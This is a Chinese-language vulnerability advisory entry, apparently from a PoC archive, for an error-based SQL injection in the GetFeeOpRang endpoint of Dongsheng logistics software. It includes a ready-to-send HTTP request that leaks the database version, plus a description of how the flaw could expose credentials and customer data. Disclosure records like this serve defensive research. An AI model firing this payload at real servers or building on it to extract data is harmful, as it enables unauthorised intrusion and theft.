---
title: 东胜物流软件 /MvcShipping/MsChFee/GetFeeOpRang SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2025-11-07'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/l0EQg2sq3DNqFCs86buTEIUvbx-FgknnigF5xymK1iWupdBBv4DXM9_hLYi51yLzTE6c65zsj2g6Fg6ERCzpBUPu7TDBp3BvuVpT8R1tFrKOsFN8Kk0uVEwkIxUwcQ
references:
- https://cn-sec.com/archives/4661973.html
- https://idocdown.com/app/articles/blogs/detail/17511
- https://www.gm7.org/archives/37536
- https://mrxn.net/jswz/dongsheng-MsBaseInfo-GetProParentModuTreeList-sqli.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2518629.html
---

# 东胜物流软件 /MvcShipping/MsChFee/GetFeeOpRang SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l0EQg2sq3DNqFCs86buTEIUvbx-FgknnigF5xymK1iWupdBBv4DXM9_hLYi51yLzTE6c65zsj2g6Fg6ERCzpBUPu7TDBp3BvuVpT8R1tFrKOsFN8Kk0uVEwkIxUwcQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

利用此漏洞，攻击者不仅可以探测数据库类型和版本（如Microsoft SQL Server），还可能进一步获取数据库中的管理员账号密码、客户信息、物流数据等敏感信息。在数据库权限较高的情况下，攻击者甚至可能向服务器写入恶意后门程序，最终完全控制服务器&nbsp;。公开信息显示，东胜物流软件存在多个SQL注入点，这表明其整体安全性存在隐患

## PoC

```http
GET /MvcShipping/MsChFee/GetFeeOpRang?limit=25&optype=modOtherRecvFeeManagement'+AND+1%3dCONVERT(int,(SELECT+%40%40version))--&page=1&start=0 HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-mvcshipping-mschfee-getfeeoprang-sql-注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-mvcshipping-mschfee-getfeeoprang-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://cn-sec.com/archives/4661973.html
- https://idocdown.com/app/articles/blogs/detail/17511
- https://www.gm7.org/archives/37536
- https://mrxn.net/jswz/dongsheng-MsBaseInfo-GetProParentModuTreeList-sqli.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2518629.html
